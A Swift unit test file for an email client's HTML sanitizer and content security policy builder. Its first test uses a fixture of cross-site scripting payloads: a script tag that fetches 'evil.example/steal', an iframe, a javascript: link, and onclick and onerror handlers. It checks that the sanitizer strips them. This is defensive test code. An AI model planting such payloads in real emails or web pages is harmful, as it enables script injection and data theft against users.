import CloudmailCore
import XCTest

final class HTMLSanitizerTests: XCTestCase {
    func testStripsActiveTagsEventHandlersAndJavascriptURLs() {
        let dirty = """
        <div onclick="alert(1)" style="color:black">
          <script>fetch("https://evil.example/steal")</script>
          <iframe src="https://evil.example/frame"></iframe>
          <a href="javascript:alert(2)">Click</a>
          <img src="https://cdn.example.com/pic.png" onerror="alert(3)">
          <p>Safe body</p>
        </div>
        """
        let clean = EmailHTMLRenderer.sanitize(dirty)
        XCTAssertFalse(clean.lowercased().contains("<script"))
        XCTAssertFalse(clean.lowercased().contains("<iframe"))
        XCTAssertFalse(clean.lowercased().contains("onclick"))
        XCTAssertFalse(clean.lowercased().contains("onerror"))
        XCTAssertFalse(clean.lowercased().contains("javascript:"))
        XCTAssertTrue(clean.contains("Safe body"))
    }

    func testCSPBlocksRemoteImagesByDefaultAndAllowsOnDemand() {
        let html = #"<p>Hello</p><img src="https://tracker.example.com/pixel.gif">"#
        let blocked = EmailHTMLRenderer.buildDocument(
            rawHTML: html,
            allowRemoteImages: false,
            isDarkAppearance: true
        )
        XCTAssertTrue(blocked.hasRemoteImages)
        XCTAssertTrue(blocked.document.contains("img-src data:;"))
        XCTAssertTrue(blocked.document.contains("default-src 'none';"))

        let allowed = EmailHTMLRenderer.buildDocument(
            rawHTML: html,
            allowRemoteImages: true,
            isDarkAppearance: false
        )
        XCTAssertTrue(allowed.hasRemoteImages)
        XCTAssertTrue(allowed.document.contains("img-src https: data:;"))
    }

    func testPlainInlineHTMLHasNoRemoteImages() {
        let html = "<p>Just a <b>note</b>.</p>"
        XCTAssertFalse(EmailHTMLRenderer.containsRemoteImages(html))
        XCTAssertFalse(EmailHTMLRenderer.isDesignedHTML(html))
        XCTAssertTrue(EmailHTMLRenderer.isDesignedHTML("<table><tr><td>Receipt</td></tr></table>"))
    }
}
